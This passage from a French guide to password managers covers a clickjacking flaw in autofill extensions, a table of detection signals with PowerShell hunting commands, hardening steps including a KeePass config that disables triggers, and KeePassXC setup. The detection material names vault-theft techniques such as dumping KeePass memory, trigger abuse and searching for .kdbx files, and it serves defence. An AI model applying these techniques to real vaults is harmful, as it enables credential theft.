En 2025, le chercheur Marek Tóth a montré qu'une page malveillante peut rendre invisible la fenêtre que l'extension insère dans le site. Vous croyez fermer un avis sur les cookies, et vous confirmez en fait le remplissage des données. Le bulletin VU#516608 du CERT/CC confirme le problème pour plusieurs produits : il conseille de mettre à jour le navigateur et l'extension et, si nécessaire, de limiter le remplissage automatique.

La base de l'attaque est la même que celle du clickjacking classique. Ici, toutefois, la fenêtre fait partie de la page, donc les défenses contre les iframes ne suffisent pas.

## Comment détecter une attaque contre un gestionnaire de mot de passe

Le signal utile est presque toujours le même : un programme qui n'a rien à faire là touche au coffre, à la configuration ou au processus.

| Ce qu'il faut chercher | Où | Pourquoi |
| --- | --- | --- |
| Un processus qui ouvre `KeePass.exe` pour lire sa mémoire | Sysmon, événement 10 | Dump ou extraction de la clé |
| Création de `.kdbx`, `.dmp` ou `export.xml` dans des dossiers inhabituels | Sysmon, événement 11 | Copie du coffre ou export |
| Recherches de `*.kdbx` en ligne de commande | Sysmon, événement 1 | Chasse aux coffres |
| Échec de déchiffrement dans Chrome | Journal Application, source Chrome, événement 257 | Un autre programme tente de lire les données |
| Accès au coffre en ligne depuis un nouvel appareil | Journal du service | Mot de passe principal ou session volés |

```powershell
# Déclencheurs restés dans les configurations des utilisateurs
Get-ChildItem C:\Users\*\AppData\Roaming\KeePass\KeePass.config.xml -ErrorAction SilentlyContinue |
  Select-String -Pattern '<Trigger>'
# Échecs de vérification de la protection de Chrome
Get-WinEvent -FilterHashtable @{LogName='Application'; ProviderName='Chrome'; Id=257} -ErrorAction SilentlyContinue
```

La première commande devrait rester vide. Si elle trouve une ligne, vérifiez que ce déclencheur a bien été créé par l'utilisateur. L'événement 257 peut aussi venir d'un profil déplacé sur un autre ordinateur : c'est un indice, pas une condamnation.

Un piège simple : placez dans un partage un fichier `.kdbx` factice, au nom crédible, et activez une alerte qui signale toute ouverture. Personne n'a de raison de l'ouvrir.

## Comment protéger le coffre de mots de passe

Pour vous, par ordre d'importance :

1. **Mot de passe principal long et à vous seul.** Six mots tirés au hasard par un programme, pas une phrase célèbre.
2. **Validation en deux étapes** sur le compte du gestionnaire et sur l'e-mail qui sert à la récupération.
3. **Verrouillage automatique** après quelques minutes et à la fermeture du portable.
4. **Mises à jour** du programme, de l'extension et du navigateur.
5. **Aucune phrase de récupération** de portefeuille de cryptomonnaies dans le coffre.
6. **Une copie de secours** du coffre, chiffrée, sur un support déconnecté.

Pour une entreprise, il faut ajouter KeePass 2.54 ou ultérieur partout, une liste d'extensions autorisées dans le navigateur, des utilisateurs sans droits d'administrateur et une recherche périodique de `.kdbx` dans les partages. Les déclencheurs peuvent être désactivés pour tous avec le [fichier de configuration imposé](https://keepass.info/help/kb/config_enf.html), `KeePass.config.enforced.xml`, dans le dossier du programme :

```xml
<?xml version="1.0" encoding="utf-8"?>
<Configuration xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance" xmlns:xsd="http://www.w3.org/2001/XMLSchema">
  <Application>
    <TriggerSystem>
      <Enabled>false</Enabled>
    </TriggerSystem>
  </Application>
</Configuration>
```

Si un coffre a déjà fuité, changer le mot de passe principal **ne suffit pas** : qui possède l'ancienne copie l'attaque avec l'ancien mot de passe. Il faut changer les mots de passe qu'il contient, en commençant par la messagerie, la banque et l'administration. Le reste du travail est dans le guide sur les fuites de données.

## Comment commencer à utiliser un gestionnaire de mot de passe, pas à pas

Inutile de tout transférer le premier jour : commencez par les comptes qui comptent.

1. **Choisissez-en un** avec le tableau ci-dessus et téléchargez-le depuis le site officiel.
2. **Créez le mot de passe principal** avec six mots au hasard. Notez-le sur une feuille et rangez-la dans un tiroir sûr jusqu'à le connaître par cœur.
3. **Préparez la récupération** et activez la validation en deux étapes.
4. **Installez l'application et l'extension** sur votre téléphone et votre ordinateur, puis réglez le verrouillage automatique.
5. **Importez les mots de passe du navigateur.** Le fichier exporté (CSV) est en clair : importez-le, puis supprimez-le et videz la corbeille.
6. **Changez les mots de passe importants** : la messagerie d'abord, puis la banque, les réseaux sociaux et les boutiques où la carte est enregistrée. Faites-les générer sur 20 caractères.
7. **Désactivez l'enregistrement dans le navigateur**, pour ne pas avoir deux coffres différents.
8. **Gérez les autres sites** au fur et à mesure que vous y allez.

Avec KeePassXC, vous pouvez faire les premiers pas aussi depuis le terminal :

```bash
# Six mots aléatoires pour le mot de passe principal
keepassxc-cli diceware -W 6
# Crée le coffre et demande le mot de passe
keepassxc-cli db-create -p Vault.kdbx
# Ajoute un compte avec un mot de passe généré de 24 caractères
keepassxc-cli add -u james.miller --url https://intranet.example -g -L 24 Vault.kdbx Intranet
# Affiche le type de protection et le nombre de mots de passe faibles
keepassxc-cli db-info Vault.kdbx
```

Dans notre test avec la version 2.7.6, `db-create` a utilisé la KDF basée sur AES avec un million de tours. Si vous voulez Argon2, plus résistant aux cartes graphiques, créez le coffre depuis l'interface et vérifiez les paramètres de chiffrement.

## Questions fréquentes sur les gestionnaires de mot de passe

### Vaut-il mieux utiliser le navigateur ou un programme séparé ?

Le navigateur convient très bien si vous le gardez à jour, si vous verrouillez l'appareil et si vous restez dans le même écosystème. Le programme séparé est préférable avec plusieurs appareils, des mots de passe à partager, ou dans un contexte professionnel où l'utilisateur Windows est une cible, car il a son propre mot de passe et son propre verrouillage.

### Peut-on noter les mots de passe sur un carnet ?

Oui, c'est moins absurde qu'il n'y paraît. Un carnet ne se vole pas sur Internet. Il se perd, brûle, et peut être lu par quelqu'un qui entre chez vous, et il ne vous prévient pas si la page est fausse. C'est acceptable pour qui n'utilise pas de programme, à condition que les mots de passe soient tous différents et que le carnet reste fermé chez vous, loin de l'ordinateur. N'écrivez pas « mot de passe banque » : utilisez un indice que vous seul comprenez.

### Les codes de vérification doivent-ils être dans le même coffre ?

C'est pratique, et bien meilleur que de ne rien avoir. Mais celui qui ouvre le coffre a le mot de passe et le code ensemble. Pour l'e-mail, la banque et le gestionnaire lui-même, gardez le second facteur à part : une clé physique ou une application séparée.

## Sources

- [NCSC : ce qu'il pense des gestionnaires de mot de passe](https://www.ncsc.gov.uk/blog-post/what-does-ncsc-think-password-managers)
- [NVD : CVE-2023-32784, mot de passe principal de KeePass en mémoire](https://nvd.nist.gov/vuln/detail/CVE-2023-32784)
- [Hashcat : types de hash, avec le test de HackITA sur des coffres inventés](https://hashcat.net/wiki/doku.php?id=example_hashes)
